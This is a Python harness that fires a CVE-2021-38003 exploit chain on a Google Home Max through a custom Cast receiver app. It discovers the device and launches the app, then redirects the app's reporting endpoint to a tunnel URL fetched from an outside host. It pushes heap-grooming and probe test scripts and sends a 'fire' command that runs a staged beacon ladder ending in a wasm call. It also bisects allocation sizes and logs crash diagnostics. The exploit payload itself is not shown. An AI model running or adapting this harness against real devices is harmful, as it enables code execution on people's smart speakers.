#!/usr/bin/env python3
"""Fire the CVE-2021-38003 beacon on the Home Max and capture the stage ladder.

Protocol (castcheck receiver, fuller build):
  1. Discover the Max, connect (TLS), launch/confirm app 759D689A.
  2. Resolve the app's transportId from cc.status (NOT 'receiver-0' — that
     address silently drops custom-namespace messages).
  3. Gate on a fresh receiver:ready + a status handshake whose payload contains
     the 'beacon' field (proof the fuller build is deployed and live).
  4. Send {"type":"fire"} — the receiver self-arms the ladder
     (beacon:arming -> stage0..stageW -> done) then fires the wasm export.
  5. Poll local ingest /events for the ordered ladder; save evidence.

pychromecast 14.x notes (learned the hard way):
  - get_chromecasts(timeout=N) -> (devices, browser); devices are ready-to-use
    Chromecast objects. Do NOT construct Chromecast(host, port) manually.
  - Read live app state via getattr(cc, "status") defensively — in 14.x it is
    a property with quirks; new_cast_status is a SETTER, never call it.
  - A disconnect closes the app: every run re-launches/re-polls until
    status.app_id == APP before sending to its transportId.

Exit codes: 0 = full ladder captured (stageW + fire), 1 = anything less.
"""
import json
import os
import sys
import time
from datetime import datetime

import requests
import pychromecast as pycc

NS = "urn:x-cast:castcheck.control"
APP = "759D689A"
INGEST = "http://localhost:8080"
HERE = os.path.dirname(os.path.abspath(__file__))
CAPTURES = os.path.join(HERE, "captures")

DISCOVER_S = 6
APP_POLL_S = 25
READY_WAIT_S = 8
HANDSHAKE_S = 15
SUITE_WAIT_S = 90        # wait for the test suite 'done' before firing
FIRE_WINDOW_S = 90       # capture window after fire (beacon chain + report)
POST_FIRE_SWEEP_S = 4
# Optional: restrict the ladder to a single size via env (hex or dec int).
# Lets us bisect the ceiling with one size per fresh app boot.
SINGLE_SIZE = os.environ.get("CASTCHECK_SIZE")
# The test list pushed to the receiver via setTests (overrides the stale
# localStorage list on the device). probe-big.js runs LAST: it is the only
# OOM-risky test, so a renderer death there cannot eat the other results.
NEW_TESTS = [
    "/castcheck/tests/dynamic-newfunction.js",
    "/castcheck/tests/canvas-readback.js",
    "/castcheck/tests/ladder-probe.js",
    "/castcheck/tests/t30632.js",
    "/castcheck/tests/t30632groom.js",
    "/castcheck/tests/t30551.js?v=2",
    "/castcheck/tests/t30551probe.js?v=1",
    "/castcheck/tests/t30551probe2.js?v=1",
    "/castcheck/tests/probe-limits.js",
    "/castcheck/tests/probe-big.js",
]


def events():
    """Fetch recent ingest events (deduped on the server by eventId)."""
    try:
        return requests.get(f"{INGEST}/events?last=400", timeout=10).json()
    except Exception:
        return []


def cur_status(cc):
    """Return cc.status iff it shows our app active with a transport_id."""
    try:
        s = getattr(cc, "status", None)
    except Exception:
        return None
    if callable(s):
        try:
            s = s()
        except Exception:
            return None
    if s is not None and getattr(s, "app_id", None) == APP and getattr(s, "transport_id", None):
        return s
    return None


def discover():
    print(f"[*] Discovering Cast devices ({DISCOVER_S}s window)...", flush=True)
    res = pycc.get_chromecasts(timeout=DISCOVER_S)
    devices, browser = res if isinstance(res, tuple) else (res, None)
    for d in devices:
        print(f"    - {d.name!r}  model={getattr(d, 'model_name', None)!r}", flush=True)
    if not devices:
        print("[!] No Cast devices found.", flush=True)
        if browser:
            try:
                browser.stop_discovery()
            except Exception:
                pass
        return None, None
    target = None
    for d in devices:
        if "Living Room speaker" in (d.name or "") and "Max" in (getattr(d, "model_name", "") or ""):
            target = d
            break
    if target is None:
        for d in devices:
            if "Max" in (getattr(d, "model_name", "") or ""):
                target = d
                break
    if target is None:
        target = devices[0]
    return target, browser


def ensure_app_active(cc):
    """Return (transport_id, was_already_active). transport_id is None on failure."""
    st = cur_status(cc)
    if st:
        print(f"[*] App already active — transport_id={st.transport_id}", flush=True)
        return st.transport_id, True
    print("[*] App idle -> launching receiver (appId %s)..." % APP, flush=True)
    cc.start_app(APP)
    deadline = time.time() + APP_POLL_S
    while time.time() < deadline:
        time.sleep(2)
        st = cur_status(cc)
        if st:
            print(f"[*] App active after launch — transport_id={st.transport_id}", flush=True)
            return st.transport_id, False
    return None, False


def wait_new(pre_ids, names, timeout):
    """Poll /events until an event with one of `names` and a fresh eventId shows up."""
    deadline = time.time() + timeout
    while time.time() < deadline:
        time.sleep(1)
        for e in events():
            if e["eventId"] not in pre_ids and e["name"] in names:
                return e
    return None


def uplink_check(cc, tid, n=3, per_timeout=8):
    """Pre-fire health check: send `status` n times, count fresh replies.

    Proves the report path (device -> ingest) is healthy BEFORE we fire, so any
    later silence can be attributed to the renderer, not the link.
    Returns (ok_count, last_beacon); last_beacon is the beacon field (dict/None)
    of the last reply.
    """
    ok = 0
    last_beacon = None
    for _ in range(n):
        pre_ids = {e["eventId"] for e in events()}
        t0 = time.time()
        try:
            cc.socket_client.send_message(tid, NS, {"type": "status", "args": []})
        except Exception as ex:
            print(f"    uplink send failed: {ex}", flush=True)
            continue
        reply = None
        deadline = time.time() + per_timeout
        while time.time() < deadline and reply is None:
            for e in events():
                if e["eventId"] not in pre_ids and e["name"] == "status":
                    reply = e
                    break
            if reply is None:
                time.sleep(1)
        if reply:
            ok += 1
            p = reply.get("payload") or {}
            last_beacon = p.get("beacon")
            print(f"    uplink OK in {time.time() - t0:.1f}s "
                  f"beacon={json.dumps(last_beacon) if last_beacon is not None else '-'}",
                  flush=True)
        else:
            print(f"    uplink LOST after {time.time() - t0:.1f}s", flush=True)
        time.sleep(1)
    return ok, last_beacon


def liveness_probe(cc, tid, timeout=12):
    """Send one `status` and wait for a fresh reply.

    A reply proves the device's JS thread is still running (the report path was
    already validated by uplink_check). No reply within timeout => the renderer
    stalled/crashed. Returns (alive, beacon, ua).
    """
    pre_ids = {e["eventId"] for e in events()}
    try:
        cc.socket_client.send_message(tid, NS, {"type": "status", "args": []})
    except Exception:
        return False, None, ""
    deadline = time.time() + timeout
    while time.time() < deadline:
        for e in events():
            if e["eventId"] not in pre_ids and e["name"] == "status":
                p = e.get("payload") or {}
                return True, p.get("beacon"), (p.get("ua") or "")
        time.sleep(1)
    return False, None, ""


def main():
    # 0) Ingest server must be up before we touch the device.
    try:
        requests.get(f"{INGEST}/events?last=1", timeout=5)
    except Exception as e:
        print(f"[!] Ingest server {INGEST} unreachable: {e}", flush=True)
        return 1
    print("[*] Ingest server reachable.", flush=True)

    cc, browser = discover()
    if cc is None:
        return 1
    print(f"[*] Target: {cc.name!r} (model={getattr(cc, 'model_name', None)!r})", flush=True)

    baseline_ids = {e["eventId"] for e in events()}
    print(f"[*] Baseline: {len(baseline_ids)} existing events (all excluded from capture)", flush=True)

    exit_code = 1
    try:
        print("[*] Starting connection (TLS)...", flush=True)
        cc.start()
        time.sleep(3)

        tid, was_already_active = ensure_app_active(cc)
        if not tid:
            print("[!] FATAL: app did not become active within %ds" % APP_POLL_S, flush=True)
            return 1
        pre_handshake = {e["eventId"] for e in events()}

        # If the app was already running from a prior session its JS context may be
        # stale — prefer a fresh boot. Reboot it once now that we hold the transportId.
        if was_already_active:
            print("[*] App pre-active from a prior session -> re-launching for a fresh JS context...", flush=True)
            cc.start_app(APP)
            new_tid = None
            deadline = time.time() + APP_POLL_S
            while time.time() < deadline and new_tid is None:
                time.sleep(2)
                st = cur_status(cc)
                if st:
                    new_tid = st.transport_id
            if not new_tid:
                print("[!] FATAL: re-launch failed", flush=True)
                return 1
            tid = new_tid
            print(f"[*] Fresh boot — transport_id={tid}", flush=True)
            pre_handshake = {e["eventId"] for e in events()}

        # Gate on a fresh receiver:ready (device booted the receiver + armed listener).
        ready = wait_new(pre_handshake, {"receiver:ready"}, READY_WAIT_S)
        if ready:
            ep = (ready.get("payload") or {}).get("endpoint")
            print(f"[*] receiver:ready — endpoint={ep}", flush=True)
        else:
            print("[!] WARNING: no fresh receiver:ready within %ds — app may have been "
                  "freshly booted already; proceeding to handshake." % READY_WAIT_S, flush=True)
        time.sleep(2)  # let the control listener finish arming post-boot

        # Handshake: status. The FULLER build's status payload carries a 'beacon' field.
        def send(typ, args=None):
            cc.socket_client.send_message(tid, NS, {"type": typ, "args": args or []})

        # ---- Point the receiver at the CURRENT ingest endpoint FIRST ----
        # The trycloudflare URL changes on every tunnel restart; config.json
        # is the source of truth. A page that loaded a stale (dead) endpoint
        # cannot report at all — fix it before the first handshake.
        try:
            ep = requests.get("https://xondesk.com/castcheck/config.json",
                              timeout=10).json().get("endpoint")
        except Exception:
            ep = None
        if ep:
            print(f"[*] setEndpoint -> {ep}", flush=True)
            try:
                send("setEndpoint", [ep])
            except Exception as ex:
                print(f"    setEndpoint send failed: {ex}", flush=True)

        def do_handshake(tid_, timeout_s):
            pre_hs = {e["eventId"] for e in events()}
            print("[*] Handshake: sending status on %s..." % tid_, flush=True)
            try:
                cc.socket_client.send_message(tid_, NS, {"type": "status", "args": []})
            except Exception as ex:
                print(f"    handshake send failed: {ex}", flush=True)
                return None
            deadline = time.time() + timeout_s
            while time.time() < deadline:
                time.sleep(2)
                for e in events():
                    if e["eventId"] not in pre_hs and e["name"] == "status":
                        return e
            return None

        st_ev = do_handshake(tid, HANDSHAKE_S)
        if st_ev is None:
            # One retry with a fresh app boot — the first launch may have hit a
            # cold renderer that never came up.
            print("[!] No status reply — retrying once after quit_app + relaunch...", flush=True)
            try:
                cc.quit_app()
            except Exception as ex:
                print(f"    quit_app failed: {ex}", flush=True)
            time.sleep(5)
            cc.start_app(APP)
            new_tid = None
            deadline = time.time() + APP_POLL_S
            while time.time() < deadline and new_tid is None:
                time.sleep(2)
                st = cur_status(cc)
                if st:
                    new_tid = st.transport_id
            if not new_tid:
                print("[!] FATAL: relaunch failed", flush=True)
                return 1
            tid = new_tid
            print(f"[*] Fresh boot — transport_id={tid}", flush=True)
            st_ev = do_handshake(tid, HANDSHAKE_S)
        if st_ev is None:
            print("[!] FATAL: no status reply on transportId %s (handshake failed)" % tid, flush=True)
            return 1
        p = st_ev.get("payload") or {}
        beacon_field = p.get("beacon")
        ua = p.get("ua") or ""
        print(f"[*] STATUS landed: beacon={json.dumps(beacon_field) if beacon_field is not None else 'MISSING'}", flush=True)
        print(f"    ua={ua[:120]}", flush=True)
        if not isinstance(beacon_field, dict):
            print("[!] WARNING: status has NO beacon field -> MINIMAL build is live, "
                  "deploy has not propagated. Fire will only echo.", flush=True)
            # Fall through: capture whatever the device returns as evidence.

        # ---- Push the current test list + run the suite BEFORE firing ----
        # setTests overrides the device's stale localStorage list; runSuite
        # executes it. Results land in /events as test:* events. probe-big.js
        # is LAST (the only OOM-risky test): if the renderer dies there, every
        # earlier result is already reported. Fire proceeds either way.
        print("[*] setTests(%d tests) + runSuite..." % len(NEW_TESTS), flush=True)
        try:
            send("setTests", [NEW_TESTS])
        except Exception as ex:
            print(f"    setTests send failed: {ex}", flush=True)
        pre_set = {e["eventId"] for e in events()}
        deadline = time.time() + 10
        got_set = False
        while time.time() < deadline:
            time.sleep(1)
            for e in events():
                if e["eventId"] not in pre_set and e["name"] == "tests:set":
                    got_set = True
                    break
            if got_set:
                break
        if not got_set:
            print("[!] WARNING: no tests:set reply — receiver may predate setTests; "
                  "the suite will run the stale stored list.", flush=True)
        send("runSuite")
        suite_events, seen_suite = [], set()
        deadline = time.time() + SUITE_WAIT_S
        suite_done = False
        while time.time() < deadline:
            time.sleep(2)
            for e in events():
                nm = e["name"]
                if e["eventId"] in seen_suite:
                    continue
                if nm.startswith("test:") or nm in ("suite:start", "done", "tests:set"):
                    seen_suite.add(e["eventId"])
                    suite_events.append(e)
                    # Only accept a 'done' that covers the FULL pushed list —
                    # stale suites from earlier boots also emit 'done'.
                    if nm == "done":
                        pl = e.get("payload") or {}
                        if not pl.get("cancelled") and len(pl.get("results") or []) >= len(NEW_TESTS):
                            suite_done = True
            if suite_done:
                break
        print(f"[*] Suite {'DONE' if suite_done else 'TIMED OUT — proceeding to fire'} "
              f"({len(suite_events)} events captured)", flush=True)

        # ---- Diagnostics container (saved into the evidence file) ----
        diag = {
            "uplink_ok": None,
            "uplink_total": None,
            "beacon_at_handshake": beacon_field,
            "ua": ua,
            "endpoint": (ready.get("payload") or {}).get("endpoint") if ready else None,
            "liveness_after_fire": None,
            "app_alive_at_end": None,
            "reason": None,
        }

        # ---- Pre-fire uplink health check (proves the report path before we fire) ----
        print("[*] Pre-fire uplink check (3x status)...", flush=True)
        ok_count, _last = uplink_check(cc, tid, n=3)
        diag["uplink_ok"], diag["uplink_total"] = ok_count, 3
        if ok_count == 0:
            print("[!] WARNING: uplink check got 0/3 replies — report path may be down.", flush=True)

        # Fire. The fuller build self-arms: beacon:arming -> ladder -> done -> fire.
        pre_fire = {e["eventId"] for e in events()}
        fire_args = {}
        if SINGLE_SIZE:
            # Parse the single-size override (hex or dec) and send it in the
            # fire payload so the receiver restricts its ladder to one size.
            try:
                sv = int(SINGLE_SIZE, 0)
                fire_args = {"size": sv}
                print(f"[*] Single-size mode: firing at 0x{sv:x} ({sv} bytes)", flush=True)
            except ValueError:
                print(f"[!] WARNING: bad CASTCHECK_SIZE={SINGLE_SIZE!r}; ignoring", flush=True)
        if fire_args:
            sz = fire_args.get("size", 0)
            print(f"[*] FIRING beacon — sending fire(size=0x{sz:x}) to {tid} "
                  f"({FIRE_WINDOW_S}s window)...", flush=True)
        else:
            print(f"[*] FIRING beacon — sending {{'type':'fire'}} to {tid} "
                  f"({FIRE_WINDOW_S}s window)...", flush=True)
        cc.socket_client.send_message(tid, NS, {"type": "fire", "args": [fire_args]})
        new, seen = [], set()
        stalled = False          # liveness probe: JS thread unresponsive
        app_died = False         # Cast evicted the app mid-ladder
        probe_done = False       # liveness probe already attempted once
        last_progress = time.time()
        deadline = time.time() + FIRE_WINDOW_S
        while time.time() < deadline:
            time.sleep(2)
            # Is the app still alive? (a crash/eviction kills the transport)
            if not cur_status(cc):
                app_died = True
                print("[!] App no longer active — renderer died mid-ladder.", flush=True)
                break
            # Collect fresh ladder events.
            progressed = False
            for e in events():
                if e["eventId"] in pre_fire or e["eventId"] in seen:
                    continue
                nm = e["name"]
                if nm.startswith("beacon:") or nm == "fire" or nm == "endpoint:set":
                    seen.add(e["eventId"])
                    new.append(e)
                    progressed = True
            names = {e["name"] for e in new}
            if progressed:
                last_progress = time.time()
            # Full ladder reached -> final sweep to catch the post-call report, then stop.
            if "beacon:stageW" in names and "fire" in names:
                print(f"[*] Ladder complete ({len(new)} events) — final sweep "
                      f"{POST_FIRE_SWEEP_S}s to catch the post-call report...", flush=True)
                time.sleep(POST_FIRE_SWEEP_S)
                for e in events():
                    if e["eventId"] in pre_fire or e["eventId"] in seen:
                        continue
                    nm = e["name"]
                    if nm.startswith("beacon:") or nm == "fire":
                        seen.add(e["eventId"])
                        new.append(e)
                break
            # Ladder started but has gone quiet: probe ONCE to distinguish
            # renderer-stall from reports-lost-in-transit, then stop early on stall.
            if (not probe_done and len(new) >= 1
                    and time.time() - last_progress > 20):
                probe_done = True
                print("[*] No ladder progress for 20s — liveness probe...", flush=True)
                alive, _beacon_now, _ua_now = liveness_probe(cc, tid, timeout=12)
                diag["liveness_after_fire"] = alive
                if alive:
                    print("    JS thread ALIVE — reports are being lost in transit; continuing.", flush=True)
                else:
                    stalled = True
                    print("    NO reply — renderer STALLED after the last reported stage.", flush=True)
                    break

        diag["app_alive_at_end"] = bool(cur_status(cc))
        if app_died:
            diag["reason"] = "app evicted/crashed mid-ladder (Cast closed the session)"
        elif stalled:
            diag["reason"] = "renderer stalled after last reported stage (JS thread unresponsive)"
        elif not probe_done and len(new) < 2:
            diag["reason"] = "no ladder events beyond arming/stage0 within window"

        # ---- Report ----
        print("=" * 72, flush=True)
        print(f"SUITE RESULTS ({len(suite_events)} events)", flush=True)
        print("=" * 72, flush=True)
        for e in suite_events:
            ptxt = json.dumps(e.get("payload", {}))
            if len(ptxt) > 400:
                ptxt = ptxt[:400] + "\u2026"
            print(f"  {e['name']:22s} {ptxt}", flush=True)

        print("=" * 72, flush=True)
        print(f"NEW DEVICE EVENTS AFTER FIRE  ({len(new)})", flush=True)
        print("=" * 72, flush=True)
        for e in new:
            ptxt = json.dumps(e.get("payload", {}))
            if len(ptxt) > 400:
                ptxt = ptxt[:400] + "\u2026"
            print(f"  {e['name']:18s} {ptxt}", flush=True)

        names = {e["name"] for e in new}
        full = ("beacon:stageW" in names) and ("fire" in names)
        if diag["reason"] is None and not full:
            diag["reason"] = "incomplete ladder (no stageW/fire)"

        print("-" * 72, flush=True)
        print(f"DIAGNOSTICS: uplink={diag['uplink_ok']}/{diag['uplink_total']} "
              f"liveness_after_fire={diag['liveness_after_fire']} "
              f"app_alive_at_end={diag['app_alive_at_end']}", flush=True)
        print(f"REASON: {diag['reason']}", flush=True)

        # Save evidence.
        os.makedirs(CAPTURES, exist_ok=True)
        stamp = datetime.now().strftime("%Y%m%d-%H%M%S")
        cap_path = os.path.join(CAPTURES, f"ladder-{stamp}.json")
        with open(cap_path, "w") as f:
            json.dump({"captured_at": stamp, "full_ladder": full,
                       "transport_id": tid, "diagnostics": diag,
                       "suite_events": suite_events, "events": new}, f, indent=2)
        print(f"[*] Evidence saved: {cap_path}", flush=True)

        if full:
            print("[+] FULL LADDER CAPTURED (stageW + fire).", flush=True)
            exit_code = 0
        else:
            print("[-] Incomplete ladder — see events + diagnostics above.", flush=True)
    finally:
        try:
            cc.disconnect()
        except Exception:
            pass
        if browser:
            try:
                browser.stop_discovery()
            except Exception:
                pass
    return exit_code


if __name__ == "__main__":
    sys.exit(main())
